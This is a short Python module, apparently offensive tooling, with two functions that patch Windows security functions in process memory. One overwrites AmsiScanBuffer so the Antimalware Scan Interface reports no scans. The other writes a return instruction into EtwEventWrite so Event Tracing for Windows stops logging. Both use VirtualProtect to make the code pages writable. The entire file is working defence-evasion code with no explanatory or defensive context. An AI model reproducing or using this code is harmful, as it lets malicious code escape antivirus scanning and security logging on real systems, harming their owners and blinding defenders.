import ctypes
import platform

def bypass_amsi():
    if platform.system() != "Windows":
        return False
    try:
        # Load amsi.dll
        amsi = ctypes.windll.amsi
        # Get address of AmsiScanBuffer
        amsi_scan_buffer = ctypes.cast(amsi.AmsiScanBuffer, ctypes.c_void_p).value
        
        # Patch bytes (x64: mov eax, 0x80070057; ret / x86: mov eax, 0x80070057; ret 0x18)
        # We will use a generic patch for x64:
        # B8 57 00 07 80 (mov eax, 0x80070057)
        # C3 (ret)
        
        patch = b"\xB8\x57\x00\x07\x80\xC3"
        
        # VirtualProtect to make memory writable
        kernel32 = ctypes.windll.kernel32
        old_protect = ctypes.c_ulong()
        
        # 0x40 is PAGE_EXECUTE_READWRITE
        res = kernel32.VirtualProtect(ctypes.c_void_p(amsi_scan_buffer), len(patch), 0x40, ctypes.byref(old_protect))
        if res == 0:
            return False
            
        # Write patch
        ctypes.memmove(amsi_scan_buffer, patch, len(patch))
        
        # Restore old protection
        kernel32.VirtualProtect(ctypes.c_void_p(amsi_scan_buffer), len(patch), old_protect, ctypes.byref(old_protect))
        return True
    except Exception:
        return False

def bypass_etw():
    if platform.system() != "Windows":
        return False
    try:
        # Load ntdll.dll
        ntdll = ctypes.windll.ntdll
        # Get address of EtwEventWrite
        etw_event_write = ctypes.cast(ntdll.EtwEventWrite, ctypes.c_void_p).value
        
        # Patch bytes for x64 (ret = 0xC3)
        # For x64, we can just write a RET instruction at the start of EtwEventWrite
        patch = b"\xC3"
        
        # VirtualProtect to make memory writable
        kernel32 = ctypes.windll.kernel32
        old_protect = ctypes.c_ulong()
        
        # 0x40 is PAGE_EXECUTE_READWRITE
        res = kernel32.VirtualProtect(ctypes.c_void_p(etw_event_write), len(patch), 0x40, ctypes.byref(old_protect))
        if res == 0:
            return False
            
        # Write patch
        ctypes.memmove(etw_event_write, patch, len(patch))
        
        # Restore old protection
        kernel32.VirtualProtect(ctypes.c_void_p(etw_event_write), len(patch), old_protect, ctypes.byref(old_protect))
        return True
    except Exception:
        return False
